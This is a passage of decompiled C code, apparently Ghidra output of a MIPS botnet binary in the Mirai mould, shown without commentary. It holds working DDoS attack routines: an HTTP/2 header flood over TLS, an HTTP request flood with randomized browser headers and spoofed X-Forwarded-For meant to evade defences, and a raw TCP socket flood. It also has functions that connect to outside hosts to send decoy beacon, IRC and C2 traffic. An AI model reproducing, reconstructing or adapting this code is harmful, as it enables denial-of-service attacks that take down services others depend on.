      (*(code *)PTR_usleep_00090084)(local_34);
    }
    piVar10 = piVar10 + 1;
  } while (piVar10 != &local_d4);
  local_3c = local_60 + 4;
  local_38 = &local_2b0;
  local_34 = &local_44;
  do {
    (*(code *)PTR___time64_0008ff40)(0);
    if (local_40 <= extraout_v1_01) {
      do {
        if (-1 < *piVar11) {
          (*(code *)PTR_close_0008fecc)();
        }
        piVar11 = piVar11 + 1;
      } while (&local_d4 != piVar11);
      return 0;
    }
    local_2c = local_60 + 6;
    piVar10 = piVar11;
    local_30 = local_60;
    do {
      iVar1 = *piVar10;
      if (iVar1 < 0) {
        iVar1 = (*(code *)PTR_socket_0008fefc)(2,2,0);
        if (-1 < iVar1) {
          (*(code *)PTR_setsockopt_0008ff44)(iVar1,6,1,local_34,4);
          (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,8,local_34,4);
          (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,0x43,local_30,0x10);
          uVar8 = (*(code *)PTR_fcntl_00090094)(iVar1,3,0);
          (*(code *)PTR_fcntl_00090094)(iVar1,4,uVar8 | 0x80);
          iVar2 = (*(code *)PTR_connect_0008ff04)(iVar1,&local_70,0x10);
          if ((iVar2 < 0) &&
             (piVar3 = (int *)(*(code *)PTR___errno_location_0009009c)(), *piVar3 == 0x96)) {
            local_2ac = 0x40000;
            local_2b0 = iVar1;
            iVar4 = (*(code *)PTR_poll_000900a0)(local_38,1,3000);
            iVar2 = -1;
            if ((0 < iVar4) && ((local_2ac & 4) != 0)) {
              local_60[4] = 4;
              (*(code *)PTR_getsockopt_000900a4)(iVar1,0xffff,0x1007,local_2c,local_3c);
              iVar2 = -(uint)(local_60[6] != 0);
            }
          }
          (*(code *)PTR_fcntl_00090094)(iVar1,4,uVar8);
          if (iVar2 == 0) {
            *piVar10 = iVar1;
          }
          else {
            (*(code *)PTR_close_0008fecc)(iVar1);
          }
        }
      }
      else {
        local_60[5] = 0x190000;
        local_60[4] = iVar1;
        iVar2 = (*(code *)PTR_poll_000900a0)(local_3c,1,0);
        if (iVar2 < 1) {
LAB_000206a0:
          iVar2 = 4;
          uVar6 = rand_next();
          local_d4 = CONCAT13(uVar6,local_d4._1_3_);
          uVar6 = rand_next();
          local_d4._1_3_ = CONCAT12(uVar6,local_d4._2_2_);
          uVar6 = rand_next();
          local_d4._2_2_ = CONCAT11(uVar6,(undefined1)local_d4);
          uVar6 = rand_next();
          local_d4 = CONCAT31(local_d4._0_3_,uVar6);
          do {
            uVar6 = rand_next();
            puVar7 = (undefined1 *)((int)&local_d4 + iVar2);
            iVar2 = iVar2 + 1;
            *puVar7 = uVar6;
          } while (iVar2 != 0x44);
          iVar2 = 0x44;
          do {
            uVar6 = rand_next();
            puVar7 = (undefined1 *)((int)&local_d4 + iVar2);
            iVar2 = iVar2 + 1;
            *puVar7 = uVar6;
          } while (iVar2 != 100);
          iVar2 = (*(code *)PTR_send_00090038)(iVar1,&local_d4,100,0x4040);
          if (iVar2 < 0) {
            piVar3 = (int *)(*(code *)PTR___errno_location_0009009c)();
            iVar2 = *piVar3;
            if (((iVar2 == 0x20) || (iVar2 == 0x83)) || (iVar2 == 0x91)) goto LAB_0002065c;
          }
        }
        else {
          if ((local_60[5] & 0x18U) == 0) {
            if ((local_60[5] & 1U) != 0) {
              (*(code *)PTR_recv_00090014)(iVar1,local_38,0x100,0x40);
            }
            goto LAB_000206a0;
          }
LAB_0002065c:
          (*(code *)PTR_close_0008fecc)(iVar1);
          *piVar10 = -1;
        }
      }
      piVar10 = piVar10 + 1;
    } while (piVar10 != &local_d4);
    (*(code *)PTR_usleep_00090084)(5000);
  } while( true );
}

// ---- hpack_hdr_indexed @ 000207ac ----

int hpack_hdr_indexed(int param_1,int param_2,byte param_3,undefined4 param_4)

{
  int iVar1;
  int iVar2;
  
  iVar1 = util_strlen(param_4);
  *(byte *)(param_1 + param_2) = param_3 | 0x40;
  iVar2 = hpack_int_len(param_1,param_2 + 1,iVar1,7);
  (*(code *)PTR_memcpy_0008ffd4)(param_1 + iVar2,param_4,iVar1);
  return iVar1 + iVar2;
}

// ---- hpack_hdr_newname @ 00020864 ----

int hpack_hdr_newname(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  iVar1 = util_strlen(param_3);
  iVar2 = util_strlen(param_4);
  *(undefined1 *)(param_1 + param_2) = 0x40;
  iVar3 = hpack_int_len(param_1,param_2 + 1,iVar1,5);
  (*(code *)PTR_memcpy_0008ffd4)(param_1 + iVar3,param_3,iVar1);
  iVar1 = hpack_int_len(param_1,iVar1 + iVar3,iVar2,7);
  (*(code *)PTR_memcpy_0008ffd4)(param_1 + iVar1,param_4,iVar2);
  return iVar2 + iVar1;
}

// ---- dispatch_h2_attack @ 0002097c ----

void dispatch_h2_attack(int param_1,int param_2,uint param_3,undefined4 param_4)

{
  bool bVar1;
  bool bVar2;
  int iVar3;
  undefined *puVar4;
  undefined *puVar5;
  int iVar6;
  undefined4 uVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  undefined1 auStack_9f8 [256];
  undefined1 auStack_8f8 [512];
  undefined1 auStack_6f8 [64];
  int local_6b8;
  undefined4 local_6b4;
  int local_6b0;
  undefined4 local_6ac;
  uint local_6a8;
  longlong local_6a0;
  undefined4 local_698 [192];
  undefined4 local_398;
  undefined1 auStack_394 [508];
  undefined4 local_198;
  undefined1 auStack_194 [252];
  undefined1 auStack_98 [64];
  undefined1 auStack_58 [40];
  undefined *local_30;
  
  (*(code *)PTR_signal_0008fe94)(0xd,1);
  local_198 = 0;
  (*(code *)PTR_memset_0008fea8)(auStack_194,0,0xfc);
  local_398 = 0;
  (*(code *)PTR_memset_0008fea8)(auStack_394,0,0x1fc);
  iVar3 = (*(code *)PTR_strncmp_0008ff48)
                    (param_1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2674,7);
  if (iVar3 == 0) {
    param_1 = param_1 + 7;
    bVar1 = true;
    bVar2 = false;
  }
  else {
    iVar3 = (*(code *)PTR_strncmp_0008ff48)
                      (param_1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x266c,8);
    bVar1 = iVar3 == 0;
    if (bVar1) {
      param_1 = param_1 + 8;
    }
    bVar2 = true;
  }
  puVar4 = (undefined *)(*(code *)PTR_strchr_00090018)(param_1,0x2f);
  puVar5 = (undefined *)(*(code *)PTR_strchr_00090018)(param_1,0x3a);
  if (puVar5 == (undefined *)0x0) {
    if (puVar4 == (undefined *)0x0) {
      util_strcpy(&local_198,param_1);
      if (((param_2 == 0) && (param_2 = 0x50, bVar1)) && (bVar2)) {
        param_2 = 0x1bb;
      }
      puVar4 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x1f98;
      iVar3 = param_2;
      goto LAB_00020b14;
    }
  }
  else if ((puVar4 == (undefined *)0x0) || (puVar5 < puVar4)) {
    iVar3 = (int)puVar5 - param_1;
    if (0xff < iVar3) {
      iVar3 = 0xff;
    }
    local_30 = puVar5;
    (*(code *)PTR_memcpy_0008ffd4)(&local_198,param_1,iVar3);
    puVar5 = local_30;
    auStack_194[iVar3 + -4] = 0;
    iVar3 = (*(code *)PTR_atoi_0008ff8c)(puVar5 + 1);
    if (((iVar3 < 1) && (iVar3 = param_2, param_2 == 0)) && (iVar3 = 0x1bb, !bVar2)) {
      iVar3 = 0x50;
    }
    if (puVar4 == (undefined *)0x0) {
      puVar4 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x1f98;
    }
    goto LAB_00020b14;
  }
  iVar3 = (int)puVar4 - param_1;
  if (0xff < iVar3) {
    iVar3 = 0xff;
  }
  (*(code *)PTR_memcpy_0008ffd4)(&local_198,param_1,iVar3);
  auStack_194[iVar3 + -4] = 0;
  iVar3 = param_2;
  if ((param_2 == 0) && (iVar3 = 0x1bb, !bVar2)) {
    iVar3 = 0x50;
  }
LAB_00020b14:
  util_strcpy(&local_398,puVar4);
  iVar6 = resolv_lookup_fast(&local_198);
  if (iVar6 != 0) {
    uVar7 = (*(code *)PTR_inet_ntoa_000900a8)(iVar6);
    util_strcpy(auStack_98,uVar7);
    util_strcpy(auStack_9f8,&local_198);
    util_strcpy(auStack_8f8,&local_398);
    util_strcpy(auStack_6f8,auStack_98);
    local_6b8 = iVar3;
    local_6b4 = param_4;
    local_6ac = util_strlen(&local_398);
    iVar3 = (*(code *)PTR_strchr_00090018)(&local_398,0x3f);
    local_6a8 = (uint)(iVar3 != 0);
    local_6a0 = (*(code *)PTR___time64_0008ff40)(0);
    local_6a0 = local_6a0 + (ulonglong)param_3;
    iVar3 = (*(code *)PTR_sysconf_0008fee8)(0x54);
    if (iVar3 < 0x41) {
      if (iVar3 < 1) {
        iVar3 = 1;
      }
    }
    else {
      iVar3 = 0x40;
    }
    iVar6 = iVar3 << 2;
    if (iVar6 < 0xc1) {
      if (iVar6 < 0x10) {
        iVar6 = 0x10;
      }
    }
    else {
      iVar6 = 0xc0;
    }
    local_6b0 = iVar3 * 0x18 + 0xc0;
    if (0x400 < local_6b0) {
      local_6b0 = 0x400;
    }
    (*(code *)PTR_pthread_attr_init_000900ac)(auStack_58);
    (*(code *)PTR_pthread_attr_setstacksize_000900b0)(auStack_58,0x30000);
    puVar8 = local_698;
    iVar3 = 0;
    puVar4 = PTR_LAB_0008feb0 + 0xe28;
    puVar9 = puVar8;
    do {
      iVar3 = iVar3 + 1;
      (*(code *)PTR_pthread_create_000900b4)(puVar9,auStack_58,puVar4,auStack_9f8);
      puVar9 = puVar9 + 1;
    } while (iVar6 != iVar3);
    (*(code *)PTR_pthread_attr_destroy_000900b8)(auStack_58);
    iVar3 = 0;
    do {
      iVar3 = iVar3 + 1;
      (*(code *)PTR_pthread_join_000900bc)(*puVar8,0);
      puVar8 = puVar8 + 1;
    } while (iVar6 != iVar3);
  }
  return;
}

// ---- h2_worker_thread @ 00020e28 ----
undefined4 h2_worker_thread(int param_1)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  byte bVar8;
  char cVar9;
  undefined4 *puVar5;
  undefined4 uVar6;
  int iVar7;
  uint uVar10;
  int iVar11;
  int iVar12;
  char *pcVar13;
  char *pcVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  undefined8 uVar18;
  int aiStack_11148 [4];
  undefined4 uStack_11138;
  char acStack_11128 [65536];
  undefined1 auStack_1128 [4096];
  undefined1 auStack_128 [24];
  undefined4 local_110;
  undefined4 local_10c;
  undefined4 local_108;
  undefined4 local_104;
  undefined4 local_100;
  undefined4 local_fc;
  undefined4 local_f8;
  undefined4 local_f4;
  undefined4 local_f0;
  undefined4 local_ec;
  undefined4 local_a8;
  int local_a4;
  int local_a0;
  undefined4 local_9c;
  undefined4 local_98;
  undefined4 local_94;
  int local_90;
  int local_8c;
  undefined4 local_88;
  undefined4 local_84;
  undefined4 local_80;
  undefined4 local_7c;
  int local_78;
  char local_74 [12];
  code *local_68;
  int local_64;
  int local_60;
  int local_5c;
  int local_58;
  int local_54;
  code *local_50;
  undefined *local_4c;
  int local_48;
  undefined4 local_44;
  undefined *local_40;
  undefined *local_3c;
  undefined *local_38;
  int local_34;
  int local_30;
  
  (*(code *)PTR_memcpy_0008ffd4)
            (auStack_128,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2660,0x18);
  local_110 = 0x1204;
  local_108 = 0x100;
  local_104 = 0x100000;
  local_100 = 0x40000ff;
  local_fc = 0xff000500;
  local_f8 = 0x400000;
  local_f4 = 0x40800;
  local_ec = 0x40000000;
  local_10c = 0;
  local_f0 = 0;
  iVar2 = util_strlen(param_1);
  local_5c = *(int *)(param_1 + 0x344);
  local_58 = param_1 + 0x100;
  iVar16 = *(int *)(param_1 + 0x350);
  iVar17 = *(int *)(param_1 + 0x34c);
  header_get_random_h2_bundle(&local_a8);
  local_44 = 0x26;
  if (iVar16 == 0) {
    local_44 = 0x3f;
  }
  local_4c = PTR_PTR_0008ff24 + -0x1dfc;
  local_38 = PTR_LAB_0008feb0;
  do {
    while( true ) {
      uVar18 = (*(code *)PTR___time64_0008ff40)(0);
      iVar16 = (int)((ulonglong)uVar18 >> 0x20);
      if ((*(int *)(param_1 + 0x358) <= iVar16) &&
         ((*(int *)(param_1 + 0x358) != iVar16 || (*(uint *)(param_1 + 0x35c) <= (uint)uVar18)))) {
        return 0;
      }
      uStack_11138 = 0;
      iVar16 = tls_connect(param_1 + 0x300,param_1,*(undefined4 *)(param_1 + 0x340),4000);
      if (iVar16 != 0) break;
      (*(code *)PTR_usleep_00090084)(1000);
    }
    iVar3 = tls_get_fd(iVar16);
    if (-1 < iVar3) {
      local_74[0] = '\0';
      local_74[1] = '\0';
      local_74[2] = '\0';
      local_74[3] = '\x01';
      uStack_11138 = 4;
      (*(code *)PTR_setsockopt_0008ff44)(iVar3,6,1,local_74);
    }
    iVar3 = tls_write(iVar16,auStack_128,0x40);
    if (0 < iVar3) {
      iVar3 = 1;
      uVar4 = rand_next();
      uVar10 = *(int *)(param_1 + 0x348) - 0x5f;
      if (uVar10 == 0) {
        trap(0x1c00);
      }
      local_60 = (uVar4 % uVar10 + 0x60) * 2;
      local_50 = (code *)(local_38 + -0xe80);
      while (iVar3 < local_60) {
        uVar18 = (*(code *)PTR___time64_0008ff40)(0);
        iVar7 = (int)((ulonglong)uVar18 >> 0x20);
        if ((*(int *)(param_1 + 0x358) <= iVar7) &&
           ((*(int *)(param_1 + 0x358) != iVar7 || (*(uint *)(param_1 + 0x35c) <= (uint)uVar18))))
        break;
        local_48 = iVar3 + 0x40;
        local_68 = (code *)(PTR_LAB_0008feb0 + 0x7ac);
        local_40 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2628;
        local_3c = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2618;
        iVar7 = 0;
        do {
          iVar12 = iVar7 + 9;
          iVar11 = iVar7 + 10;
          cVar9 = -0x7d;
          if ((local_5c != 1) && (cVar9 = -0x7e, local_5c == 2)) {
            local_64 = iVar11;
            local_54 = iVar12;
            bVar8 = rand_next();
            cVar9 = -0x7d - (bVar8 & 1);
            iVar11 = local_64;
            iVar12 = local_54;
          }
          acStack_11128[iVar12] = cVar9;
          local_34 = iVar7 + 0xb;
          acStack_11128[iVar11] = -0x79;
          uVar10 = rand_next();
          iVar11 = local_34;
          local_54 = (uVar10 & 0x1c) * 2;
          local_64 = *(int *)(local_4c + local_54 + 4);
          pcVar13 = local_74;
          uVar4 = uVar10;
          iVar12 = 0;
          do {
            iVar15 = iVar12;
            *pcVar13 = (char)(uVar4 % 10) + '0';
            bVar1 = 9 < uVar4;
            pcVar13 = pcVar13 + 1;
            uVar4 = uVar4 / 10;
            iVar12 = iVar15 + 1;
          } while (bVar1);
          uVar10 = uVar10 & 3;
          iVar12 = iVar17;
          if (uVar10 != 0) {
            iVar12 = iVar17 + local_64 + 2 + iVar15 + 1;
          }
          acStack_11128[iVar11] = '\x04';
          iVar11 = (*local_50)(acStack_11128,iVar7 + 0xc,iVar12,7);
          pcVar13 = acStack_11128 + iVar11;
          if (uVar10 == 0) {
            local_64 = iVar17 + iVar11;
            (*(code *)PTR_memcpy_0008ffd4)(pcVar13,local_58,iVar17);
            iVar11 = local_64;
          }
          else {
            local_34 = iVar15;
            local_30 = iVar17 + iVar11;
            (*(code *)PTR_memcpy_0008ffd4)(pcVar13,local_58,iVar17);
            acStack_11128[local_30] = (char)local_44;
            puVar5 = (undefined4 *)(local_4c + local_54);
            local_54 = local_30 + 1;
            (*(code *)PTR_memcpy_0008ffd4)(acStack_11128 + local_30 + 1,*puVar5,local_64);
            pcVar13 = acStack_11128 + local_64 + local_54;
            *pcVar13 = '=';
            iVar11 = local_34;
            do {
              pcVar14 = local_74 + iVar11;
              iVar11 = iVar11 + -1;
              pcVar13[1] = *pcVar14;
              pcVar13 = pcVar13 + 1;
            } while (iVar11 != -1);
            iVar11 = local_34 + local_64 + local_54 + 2;
          }
          uVar4 = 0x10000;
          acStack_11128[iVar11] = '\x01';
          iVar11 = (*local_50)(acStack_11128,iVar11 + 1,iVar2,7);
          *(int *)((int)aiStack_11148 + (uVar4 | 0x10e4)) = iVar11;
          (*(code *)PTR_memcpy_0008ffd4)(acStack_11128 + iVar11,param_1,iVar2);
          uVar6 = (*local_68)(acStack_11128,iVar2 + local_64,0x3a,local_a8);
          uVar6 = (*local_68)(acStack_11128,uVar6,0x13,local_9c);
          uVar6 = (*local_68)(acStack_11128,uVar6,0x11,local_98);
          iVar11 = (*local_68)(acStack_11128,uVar6,0x10,local_94);
          if ((local_90 != 0) &&
             (local_64 = iVar11, uVar4 = rand_next(), iVar11 = local_64, (uVar4 & 3) == 0)) {
            iVar11 = (*local_68)(acStack_11128,local_64,0x18,local_90);
          }
          if ((local_8c != 0) &&
             (local_64 = iVar11, uVar4 = rand_next(), iVar11 = local_64, (uVar4 & 3) != 0)) {
            iVar11 = hpack_hdr_newname(acStack_11128,local_64,
                                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2644,
                                       local_8c);
          }
          uVar6 = hpack_hdr_newname(acStack_11128,iVar11,local_40,local_88);
          uVar6 = hpack_hdr_newname(acStack_11128,uVar6,local_3c,local_84);
          uVar6 = hpack_hdr_newname(acStack_11128,uVar6,
                                    PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2608,local_80
                                   );
          iVar11 = hpack_hdr_newname(acStack_11128,uVar6,
                                     PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x25f8,
                                     local_7c);
          if ((local_a4 != 0) &&
             (iVar11 = hpack_hdr_newname(acStack_11128,iVar11,
                                         PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x25e8),
             local_a0 != 0)) {
            iVar11 = hpack_hdr_newname(acStack_11128,iVar11,
                                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x25dc);
          }
          iVar12 = iVar11 - iVar7;
          if (local_78 != 0) {
            iVar11 = hpack_hdr_newname(acStack_11128,iVar11,
                                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x25c8);
            iVar12 = iVar11 - iVar7;
          }
          iVar12 = iVar12 + -9;
          acStack_11128[iVar7] = (char)((uint)iVar12 >> 0x10);
          acStack_11128[iVar7 + 2] = (char)iVar12;
          acStack_11128[iVar7 + 3] = '\x01';
          acStack_11128[iVar7 + 4] = '\x05';
          acStack_11128[iVar7 + 5] = (char)((uint)iVar3 >> 0x18);
          acStack_11128[iVar7 + 1] = (char)((uint)iVar12 >> 8);
          acStack_11128[iVar7 + 6] = (char)((uint)iVar3 >> 0x10);
          acStack_11128[iVar7 + 7] = (char)((uint)iVar3 >> 8);
          acStack_11128[iVar7 + 8] = (char)iVar3;
          iVar3 = iVar3 + 2;
        } while ((local_48 != iVar3) && (iVar7 = iVar11, iVar3 < local_60));
        iVar7 = tls_write(iVar16,acStack_11128,iVar11);
        if (iVar7 < 1) break;
        tls_read_nb(iVar16,auStack_1128,0x1000);
      }
    }
    tls_close(iVar16);
  } while( true );
}

// ---- bypass11_thread @ 00021884 ----
undefined4 bypass11_thread(int param_1)

{
  int iVar1;
  uint uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  int iVar5;
  undefined *puVar6;
  char *pcVar7;
  uint uVar8;
  undefined *puVar9;
  undefined *puVar10;
  undefined8 uVar11;
  undefined1 auStack_3270 [8192];
  undefined4 local_1270 [1024];
  char local_270;
  char local_26f;
  undefined4 auStack_70 [10];
  int local_48;
  undefined *local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  puVar9 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x25c4;
  puVar10 = PTR_PTR_0008ff24 + -0x410;
  do {
    uVar11 = (*(code *)PTR___time64_0008ff40)(0);
    iVar1 = (int)((ulonglong)uVar11 >> 0x20);
    if ((*(int *)(param_1 + 0x348) <= iVar1) &&
       ((*(int *)(param_1 + 0x348) != iVar1 || (*(uint *)(param_1 + 0x34c) <= (uint)uVar11)))) {
      return 0;
    }
    iVar1 = tls_connect(param_1 + 0x300,param_1,*(undefined4 *)(param_1 + 0x340),4000,1);
    iVar5 = 1000;
    if (iVar1 != 0) {
      iVar5 = tls_get_fd(iVar1);
      if (-1 < iVar5) {
        local_1270[0] = 1;
        (*(code *)PTR_setsockopt_0008ff44)(iVar5,6,1,local_1270,4);
      }
      uVar8 = 0;
      uVar2 = rand_next();
      local_48 = uVar2 % 6 + 3;
      local_44 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
      do {
        uVar11 = (*(code *)PTR___time64_0008ff40)(0);
        iVar5 = (int)((ulonglong)uVar11 >> 0x20);
        if ((*(int *)(param_1 + 0x348) <= iVar5) &&
           ((*(int *)(param_1 + 0x348) != iVar5 || (*(uint *)(param_1 + 0x34c) <= (uint)uVar11))))
        break;
        uVar3 = header_get_random_method();
        util_strcpy(&local_270,param_1 + 0x100);
        uVar2 = rand_next();
        puVar6 = puVar9;
        if ((local_270 == '/') && (local_26f == '\0')) {
          (*(code *)PTR_memcpy_0008ffd4)(auStack_70,puVar10,0x24);
          pcVar7 = (char *)auStack_70[uVar2 % 9];
          if (*pcVar7 != '\0') goto LAB_00021d74;
          (*(code *)PTR_snprintf_0008feec)
                    (local_1270,0x280,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x25bc,uVar2)
          ;
        }
        else {
          iVar5 = (*(code *)PTR_strchr_00090018)(&local_270,0x3f);
          pcVar7 = &local_270;
          if (iVar5 != 0) {
            puVar6 = local_44 + -0x25b4;
          }
LAB_00021d74:
          (*(code *)PTR_snprintf_0008feec)(local_1270,0x280,puVar6,pcVar7,uVar2);
        }
        util_strcpy(&local_270,local_1270);
        local_2c = header_get_random_ua();
        local_30 = header_get_random_accept();
        local_34 = header_get_random_accept_language();
        local_38 = header_get_random_accept_encoding();
        local_3c = header_get_random_cache_control();
        local_40 = header_get_random_sec_ch_ua();
        uVar4 = header_get_random_x_forwarded_for();
        uVar3 = (*(code *)PTR_snprintf_0008feec)
                          (local_1270,0x1000,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x25ac
                           ,uVar3,&local_270,param_1,local_2c,local_30,local_34,local_38,local_3c,
                           local_40,uVar4);
        iVar5 = tls_write(iVar1,local_1270,uVar3);
        if (iVar5 < 1) break;
        tls_read_nb(iVar1,auStack_3270,0x2000);
        if (uVar8 == 0) {
LAB_00021d8c:
          uVar2 = rand_next();
          iVar5 = uVar2 % 0x4e21 + 5000;
        }
        else {
          uVar2 = rand_next();
          uVar2 = (uVar2 & 3) + 3;
          if (uVar2 == 0) {
            trap(0x1c00);
          }
          if (uVar8 % uVar2 != 0) goto LAB_00021d8c;
          uVar2 = rand_next();
          iVar5 = uVar2 % 0x11171 + 30000;
        }
        uVar8 = uVar8 + 1;
        (*(code *)PTR_usleep_00090084)(iVar5);
      } while ((int)uVar8 < local_48);
      tls_close(iVar1);
      uVar2 = rand_next();
      iVar5 = uVar2 % 0x2ee1 + 3000;
    }
    (*(code *)PTR_usleep_00090084)(iVar5);
  } while( true );
}

// ---- nb_connect.constprop.0 @ 00021dbc ----

uint nb_connect_constprop_0(undefined4 param_1,undefined4 param_2)

{
  uint uVar1;
  int iVar2;
  undefined1 auStack_b8 [128];
  undefined2 local_38;
  undefined2 local_36;
  undefined4 local_34;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = 0;
  local_18 = 4;
  uVar1 = (*(code *)PTR_socket_0008fefc)(2,2,0);
  if (-1 < (int)uVar1) {
    (*(code *)PTR_fcntl_00090094)(uVar1,4,0x80);
    local_38 = 2;
    local_36 = (*(code *)PTR_htons_0008ff00)(param_2);
    local_34 = (*(code *)PTR_inet_addr_0009000c)(param_1);
    iVar2 = (*(code *)PTR_connect_0008ff04)(uVar1,&local_38,0x10);
    if (iVar2 == 0) {
      return uVar1;
    }
    iVar2 = (*(code *)PTR_memset_0008fea8)(auStack_b8,0,0x80);
    *(int *)(iVar2 + (uVar1 >> 5) * 4) = 1 << (uVar1 & 0x1f);
    local_24 = 0;
    local_28 = 0;
    local_20 = 0;
    local_1c = 800000;
    iVar2 = (*(code *)PTR___select_time64_00090058)(uVar1 + 1,0,iVar2,0,&local_28);
    if ((0 < iVar2) &&
       ((*(code *)PTR_getsockopt_000900a4)(uVar1,0xffff,0x1007,&local_14,&local_18), local_14 == 0))
    {
      return uVar1;
    }
    (*(code *)PTR_close_0008fecc)(uVar1);
  }
  return 0xffffffff;
}

// ---- fake_http_beacon.constprop.0 @ 00021f60 ----

void fake_http_beacon_constprop_0(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  undefined4 extraout_v1;
  undefined1 auStack_410 [1028];
  
  iVar1 = nb_connect_constprop_0(param_1,0x1bb);
  if (-1 < iVar1) {
    (*(code *)PTR___time64_0008ff40)(0);
    iVar2 = (*(code *)PTR_snprintf_0008feec)
                      (auStack_410,0x400,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2404,
                       param_2,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x22f0,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x14b0,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x14c0,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x22f8,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x14b0,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x14c0,extraout_v1);
    if (0 < iVar2) {
      (*(code *)PTR_send_00090038)(iVar1,auStack_410,iVar2,0x4000);
    }
    (*(code *)PTR_close_0008fecc)(iVar1);
  }
  return;
}

// ---- fake_irc.constprop.0 @ 0002205c ----

void fake_irc_constprop_0(void)

{
  int iVar1;
  undefined1 auStack_210 [516];
  
  iVar1 = nb_connect_constprop_0(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x22a8,0x1a0b);
  if (-1 < iVar1) {
    (*(code *)PTR_snprintf_0008feec)
              (auStack_210,0x200,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2298,
               PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1498,
               PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1498,
               PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x14b0,
               PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x14c0,
               PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x14c0);
    (*(code *)PTR_send_00090038)(iVar1,auStack_210,0x96,0x4000);
    (*(code *)PTR_close_0008fecc)(iVar1);
  }
  return;
}

// ---- fake_c2_frame.constprop.0 @ 0002212c ----

void fake_c2_frame_constprop_0(undefined4 param_1)

{
  int iVar1;
  undefined2 local_88;
  undefined1 local_86;
  undefined1 auStack_85 [125];
  
  iVar1 = nb_connect_constprop_0(param_1,0x20fb);
  if (-1 < iVar1) {
    local_88 = 0x25;
    local_86 = 0;
    (*(code *)PTR_memcpy_0008ffd4)
              (auStack_85,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x14b0,0x24);
    (*(code *)PTR_send_00090038)(iVar1,&local_88,0x27,0x4000);
    (*(code *)PTR_close_0008fecc)(iVar1);
  }
  return;
}

// ---- http_emit.constprop.0 @ 000221cc ----

undefined4 http_emit_constprop_0(int param_1,undefined4 param_2,int *param_3,undefined4 param_4)

{
  int iVar1;
  undefined4 uVar2;
  
  iVar1 = (*(code *)PTR_vsnprintf_000900f8)(param_1 + *param_3,0x800 - *param_3,param_4);
  uVar2 = 0xffffffff;
  if (-1 < iVar1) {
    uVar2 = 0xffffffff;
    if (iVar1 + *param_3 < 0x800) {
      *param_3 = iVar1 + *param_3;
      uVar2 = 0;
    }
  }
  return uVar2;
}

// ---- build_http_request.constprop.0 @ 0002224c ----
undefined4 build_http_request_constprop_0(undefined4 param_1)

{
  bool bVar1;
  bool bVar2;
  uint uVar3;
  uint uVar4;
  undefined4 uVar5;
  int iVar6;
  undefined4 uVar7;
  undefined *puVar8;
  undefined *puVar9;
  undefined *puVar10;
  undefined *puVar11;
  undefined4 extraout_v1;
  uint uVar12;
  undefined *puVar13;
  undefined4 uVar14;
  undefined *puVar15;
  undefined1 auStack_198 [192];
  undefined auStack_d8 [160];
  undefined4 local_38 [2];
  undefined *local_30;
  undefined4 local_2c;
  
  uVar3 = rand_next();
  uVar3 = uVar3 % 100;
  if (uVar3 < 0x32) {
    bVar1 = false;
    puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2250;
  }
  else if (uVar3 < 0x46) {
    bVar1 = true;
    puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x224c;
  }
  else if (uVar3 < 0x50) {
    bVar1 = false;
    puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2244;
  }
  else if (uVar3 < 0x56) {
    bVar1 = false;
    puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x223c;
  }
  else {
    bVar1 = true;
    if (uVar3 < 0x5c) {
      puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2234;
    }
    else if (uVar3 < 0x60) {
      puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2230;
    }
    else {
      bVar1 = false;
      puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2228;
    }
  }
  uVar3 = rand_next();
  uVar3 = uVar3 % 10;
  if (uVar3 == 0) {
